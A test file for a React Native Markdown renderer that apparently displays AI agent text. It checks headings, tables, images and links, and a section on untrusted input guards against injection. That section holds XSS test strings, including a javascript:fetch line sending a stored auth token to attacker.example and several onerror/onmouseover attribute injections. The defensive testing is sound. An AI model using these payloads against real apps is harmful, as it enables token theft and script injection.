import { fireEvent, render, screen } from "@testing-library/react-native";
import { Linking } from "react-native";

import { Text } from "../Text";
import { Markdown } from "./Markdown";
import { parse, plainText, type Block, type Inline } from "./parse";

// The cases of phone/src/lib/markdown.test.tsx. The page compares HTML; here
// the tree parse() builds stands in for the markup, and the drawn parts are
// checked by role and name.

const p = (...kids: Inline[]): Block => ({ t: "p", kids });

/** Every link in a tree. */
function links(blocks: Block[]): { href: string; kids: Inline[] }[] {
  const out: { href: string; kids: Inline[] }[] = [];
  const walk = (kids: Inline[]) =>
    kids.forEach((k) => {
      if (typeof k === "string" || k.t === "br" || k.t === "code" || k.t === "pic") return;
      if (k.t === "a") out.push(k);
      walk(k.kids);
    });
  for (const b of blocks) {
    if (b.t === "p" || b.t === "h") walk(b.kids);
    else if (b.t === "ul" || b.t === "ol") b.items.forEach(walk);
    else if (b.t === "quote") out.push(...links(b.blocks));
    else if (b.t === "table") [b.head, ...b.rows].flat().forEach((c) => walk(c.kids));
  }
  return out;
}

/** Every inline node of a kind, anywhere in a tree. */
function find(blocks: Block[], t: string): Inline[] {
  const out: Inline[] = [];
  const walk = (kids: Inline[]) =>
    kids.forEach((k) => {
      if (typeof k === "string") return;
      if (k.t === t) out.push(k);
      if ("kids" in k) walk(k.kids);
    });
  for (const b of blocks) {
    if (b.t === "p" || b.t === "h") walk(b.kids);
    else if (b.t === "ul" || b.t === "ol") b.items.forEach(walk);
    else if (b.t === "quote") out.push(...find(b.blocks, t));
    else if (b.t === "table") [b.head, ...b.rows].flat().forEach((c) => walk(c.kids));
  }
  return out;
}

/** All the words drawn on screen. */
const words = (json: unknown): string => {
  if (json == null) return "";
  if (typeof json === "string") return json;
  if (Array.isArray(json)) return json.map(words).join("");
  return words((json as { children?: unknown }).children);
};

describe("Markdown", () => {
  it("renders headings, capped at h3", async () => {
    expect(parse("# Title\n\n## Sub\n\n#### Deep")).toEqual([
      { t: "h", level: 1, kids: ["Title"] },
      { t: "h", level: 2, kids: ["Sub"] },
      { t: "h", level: 3, kids: ["Deep"] },
    ]);
    await render(<Markdown src={"# Title\n\n## Sub"} />);
    expect(screen.getByRole("header", { name: "Title" })).toBeTruthy();
    expect(screen.getByRole("header", { name: "Sub" })).toBeTruthy();
  });

  it("renders unordered and ordered lists", async () => {
    expect(parse("- a\n- b **bold**\n\n1. one\n2) two")).toEqual([
      { t: "ul", items: [["a"], ["b ", { t: "b", kids: ["bold"] }]] },
      { t: "ol", items: [["one"], ["two"]] },
    ]);
    await render(<Markdown src={"1. one\n2) two"} />);
    expect(screen.getByText("2.")).toBeTruthy();
  });

  it("renders a fenced block with a language as plain code", async () => {
    expect(parse("```rust\nfn main() {}\n```")).toEqual([{ t: "pre", lang: "rust", text: "fn main() {}", closed: true }]);
    await render(<Markdown src={"```rust\nfn main() {}\n```"} />);
    expect(screen.getByText("fn main() {}")).toBeTruthy();
  });

  it("renders inline code, italics and bold", () => {
    expect(parse("use `x < y` and _it_ and *em* and **b**")).toEqual([
      p("use ", { t: "code", text: "x < y" }, " and ", { t: "i", kids: ["it"] }, " and ", { t: "i", kids: ["em"] }, " and ", { t: "b", kids: ["b"] }),
    ]);
  });

  it("opens links with the system", async () => {
    expect(parse("see [site](https://example.com/a?b=1&c=2) now")).toEqual([
      p("see ", { t: "a", href: "https://example.com/a?b=1&c=2", kids: ["site"] }, " now"),
    ]);
    const open = jest.spyOn(Linking, "openURL").mockResolvedValue(undefined);
    await render(<Markdown src="see [site](https://example.com/a?b=1&c=2) now" />);
    await fireEvent.press(screen.getByRole("link", { name: "site" }));
    expect(open).toHaveBeenCalledWith("https://example.com/a?b=1&c=2");
    open.mockRestore();
  });

  it("does not make a link of a javascript: url", async () => {
    expect(links(parse("[x](javascript:alert(1))"))).toEqual([]);
    await render(<Markdown src="[x](javascript:alert(1))" />);
    expect(screen.queryByRole("link")).toBeNull();
  });

  it("renders quotes and keeps line breaks", () => {
    expect(parse("> quote\n> more")).toEqual([{ t: "quote", blocks: [p("quote", { t: "br" }, "more")] }]);
  });

  it("renders a table with a bar and right-aligned figures", async () => {
    const [table] = parse("| A | B |\n|---|---|\n| x | 12% |\n| y | 3 |");
    if (table.t !== "table") throw new Error("not a table");
    expect(table.head.map((c) => c.text)).toEqual(["A", "B"]);
    expect(table.rows.flat().map((c) => c.text)).toEqual(["x", "12%", "y", "3"]);
    expect(table.rows.flat().map((c) => c.kind)).toEqual([undefined, "num", undefined, "num"]);
    await render(<Markdown src={"| A | B |\n|---|---|\n| x | 12% |\n| y | 3 |"} />);
    expect(screen.getByText("2 rows · 2 columns")).toBeTruthy();
    expect(screen.getByRole("button", { name: "Open the table" })).toBeTruthy();
    expect(screen.getByText("12%")).toHaveStyle({ textAlign: "right" });
  });

  it("gives long table cells room", () => {
    const [table] = parse(`| A |\n|---|\n| ${"w".repeat(30)} |`);
    expect(table.t === "table" && table.rows[0][0].kind).toBe("long");
  });

  it("calls onTable with the table when Open is pressed", async () => {
    const onTable = jest.fn();
    await render(<Markdown src={"| A |\n|---|\n| x |"} onTable={onTable} />);
    await fireEvent.press(screen.getByRole("button", { name: "Open the table" }));
    expect(onTable).toHaveBeenCalledWith({ head: ["A"], rows: [["x"]] });
  });

  it("renders an image link as a picture and reports a tap", async () => {
    expect(find(parse("![shot](/image/abc?x=1&y=2) and ![d](https://e.com/p.png)"), "pic")).toEqual([
      { t: "pic", alt: "shot", url: "/image/abc?x=1&y=2" },
      { t: "pic", alt: "d", url: "https://e.com/p.png" },
    ]);
    const onPic = jest.fn();
    await render(<Markdown src="![shot](/image/abc?x=1&y=2) and ![d](https://e.com/p.png)" onPic={onPic} />);
    expect(screen.getAllByRole("imagebutton")).toHaveLength(2);
    await fireEvent.press(screen.getByRole("imagebutton", { name: "d" }));
    expect(onPic).toHaveBeenCalledWith("https://e.com/p.png", "d");
  });

  it("draws a picture with renderPic when given", async () => {
    const renderPic = (url: string, alt: string) => <Text testID="mine">{`${url} ${alt}`}</Text>;
    await render(<Markdown src="see ![a](/image/1)" renderPic={renderPic} />);
    expect(screen.getByTestId("mine")).toHaveTextContent("/image/1 a");
  });

  it("shows a script tag as text", async () => {
    expect(parse("<script>alert(1)</script> hi\nnext line")).toEqual([p("<script>alert(1)</script> hi", { t: "br" }, "next line")]);
    const { toJSON } = await render(<Markdown src={"<script>alert(1)</script> hi\nnext line"} />);
    expect(words(toJSON())).toBe("<script>alert(1)</script> hi\nnext line");
  });

  it("shows html in a heading, a cell and a link label as text", () => {
    const tree = parse("# <img src=x onerror=1>\n\n| <b>h</b> |\n|---|\n| <i>c</i> |\n\n[<u>l</u>](https://a.b)");
    expect(tree[0]).toEqual({ t: "h", level: 1, kids: ["<img src=x onerror=1>"] });
    expect(tree[1].t === "table" && [tree[1].head[0].kids, tree[1].rows[0][0].kids]).toEqual([["<b>h</b>"], ["<i>c</i>"]]);
    expect(links(tree)).toEqual([{ t: "a", href: "https://a.b", kids: ["<u>l</u>"] }]);
    expect(find(tree, "pic")).toEqual([]);
  });

  it("asks onDiagram for a closed fence, and falls back to code", async () => {
    const onDiagram = jest.fn((lang: string) => (lang === "chart" ? <Text testID="drawn">drawn</Text> : null));
    await render(<Markdown src={"```chart\nx\n```\n\n```text\ny\n```"} onDiagram={onDiagram} />);
    expect(onDiagram).toHaveBeenCalledTimes(2);
    expect(screen.getByTestId("drawn")).toBeTruthy();
    expect(screen.getByText("y")).toBeTruthy();
    expect(screen.queryByText("x")).toBeNull();
  });

  it("does not draw a fence that is still streaming in", async () => {
    const onDiagram = jest.fn(() => <Text>drawn</Text>);
    await render(<Markdown src={"```chart\nx"} onDiagram={onDiagram} />);
    expect(onDiagram).not.toHaveBeenCalled();
    expect(screen.getByText("x")).toBeTruthy();
  });

  it("survives control characters that look like its own markers", async () => {
    for (const src of ["a \u00021\u0002 b", "a \u00019\u0001 b", "a \u00000\u0000 b", "a \u00031\u0003 b"]) {
      const text = parse(src).map((b) => (b.t === "p" ? plainText(b.kids) : "")).join("");
      expect(text).toContain("a ");
      expect(text).toContain(" b");
      const { toJSON, unmount } = await render(<Markdown src={src} />);
      expect(words(toJSON())).toContain(" b");
      await unmount();
    }
  });

  // Agent text is untrusted (a repository or a web page can steer it). These
  // came with the fix for GHSA-756p-frh7-w9cw in the old renderer. Nothing is
  // parsed as markup in React Native, so what is left to check is that a link
  // goes to a web address with nothing of the parser's in it.
  describe("untrusted text", () => {
    const assertSafe = (tree: Block[]) => {
      for (const a of links(tree)) expect(a.href).toMatch(/^https?:\/\/[^\s<\u0000-\u0003]*$/);
      expect(JSON.stringify(tree)).not.toContain("undefined");
    };

    it("keeps an image inside a link's address out of the link", () => {
      const tree = parse(
        '[Open the build log](https://example.com/![javascript:fetch("https://attacker.example/?t="+localStorage.getItem("arakun.token"))](/onpointerdown=location=this.attributes.alt.value//))',
      );
      assertSafe(tree);
      expect(links(tree)).toEqual([]);
      const [pic] = find(tree, "pic") as { url: string; alt: string }[];
      expect(pic.url).toBe("/onpointerdown=location=this.attributes.alt.value//");
      expect(pic.alt).toMatch(/^javascript:fetch\("/);
    });

    it("keeps code inside a link's address out of the address", () => {
      const tree = parse("[log](https://example.com/`x`)");
      assertSafe(tree);
      expect(links(tree)).toEqual([]);
      expect(find(tree, "code")).toEqual([{ t: "code", text: "x" }]);
    });

    it("keeps bold inside a link's address out of the address", () => {
      const tree = parse("[x](https://e.com/**b**)");
      assertSafe(tree);
      expect(links(tree)).toEqual([]);
      expect(find(tree, "b")).toEqual([{ t: "b", kids: ["b"] }]);
    });

    it("does not let agent text bring its own placeholders", () => {
      for (const forged of ["\u00010\u0001", "\u00009\u0000", "![a](/a.png) \u00010\u0001", "[x](https://e.com/\u00010\u0001)"]) {
        const tree = parse(forged);
        assertSafe(tree);
        expect(find(tree, "pic").length).toBeLessThanOrEqual(1);
      }
    });

    it("still renders links, images and code", async () => {
      expect(links(parse("[docs](https://arakun.dev/a?b=1&c=2)"))).toEqual([{ t: "a", href: "https://arakun.dev/a?b=1&c=2", kids: ["docs"] }]);
      expect(find(parse("![plot](/image/p.png?sig=a&t=1)"), "pic")).toEqual([{ t: "pic", alt: "plot", url: "/image/p.png?sig=a&t=1" }]);
      expect(parse("run `a < b` now")).toEqual([p("run ", { t: "code", text: "a < b" }, " now")]);
      // A picture as the text of a link is still a picture in a link.
      const linked = parse("[![logo](https://arakun.dev/l.png)](https://arakun.dev/)");
      assertSafe(linked);
      expect(links(linked)).toEqual([{ t: "a", href: "https://arakun.dev/", kids: [{ t: "pic", alt: "logo", url: "https://arakun.dev/l.png" }] }]);
      const open = jest.spyOn(Linking, "openURL").mockResolvedValue(undefined);
      await render(<Markdown src="[![logo](https://arakun.dev/l.png)](https://arakun.dev/)" />);
      await fireEvent.press(screen.getByRole("link", { name: "logo" }));
      expect(open).toHaveBeenCalledWith("https://arakun.dev/");
      open.mockRestore();
    });

    it("keeps attribute quotes in agent text as text", () => {
      for (const src of [
        '[x](https://e.com/"onmouseover="alert(1))',
        '![x" onerror="alert(1)](/a.png)',
        '![x](/a.png"onerror=alert(1))',
        '**[x](https://e.com/**"**)**',
        "<img src=x onerror=alert(1)>",
      ]) {
        assertSafe(parse(src));
      }
    });
  });
});
